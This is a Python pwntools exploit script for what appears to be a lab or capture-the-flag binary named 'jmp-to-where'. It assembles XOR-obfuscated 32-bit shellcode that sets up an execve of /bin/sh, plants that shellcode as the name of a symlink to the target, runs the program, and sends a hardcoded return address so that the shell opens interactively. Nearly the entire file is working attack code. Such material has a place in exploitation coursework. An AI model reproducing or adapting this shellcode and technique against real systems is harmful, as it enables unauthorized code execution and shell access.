#!/usr/bin/env python3
from pwn import *
import os 
import sys

BIN = "/home/lab03/jmp-to-where/target"
DEBUG=False

argv = sys.argv
argc = len(argv)
if argc > 1 and argv[1] == '-d': 
    DEBUG=True
    
# so now, we need ot create a malicious symlink that will exec the code, then JMP into it. 
code = ("""
pop edi 
/*get /bin/sh from libc onto the stack */

/*XOR Magic, depends on esi which depends on length () */
push esi
pop eax
xor eax, 0x4f2b723f
xor eax, 0x47274143
push eax
/* keep the /bin/sh pointer in stack for syscall */

/* XOR Magic, depends on esi/length too */ 
/* sets the ESP to 0xffffdffb (where we want to push syscall)*/ 
push esi
pop eax
xor eax, 0x43402d2c
xor eax, 0x43402c4f
push eax /*stack -> address for syscall, p-binsh*/

/*before moving stack, set eax to 0xffffffff*/
push ebp
pop eax
dec eax
xor ax, 0x4f65
xor ax, 0x3057
push eax
pop esi /*syscall in esi*/

pop ebx
xor [ebx], esi
pop ebx 

push edi
pop eax /*eax -> 0xb*/
push ebp
pop ecx
push ebp
pop edx
""")

bytecode = asm(code)
symlink = bytecode.decode('utf-8')

#try:
#    os.unlink(symlink)
#    print(f"Symbolic link '{symlink}' removed successfully.")
#except OSError as e:
#    print(f"Error removing symbolic link: {e}")

os.symlink(BIN, symlink)
exe = './'+symlink
args = ['A']*10
if DEBUG: 
    p = gdb.debug([exe] + args, env={}, gdbscript='''
    init-pwndbg
    b *0x08049241
    continue
    ''')
else: 
    p = process([exe] + args, env={})


payload = p32(0xffffdfc5) # address of fexecve
p.sendline(payload)
p.interactive()
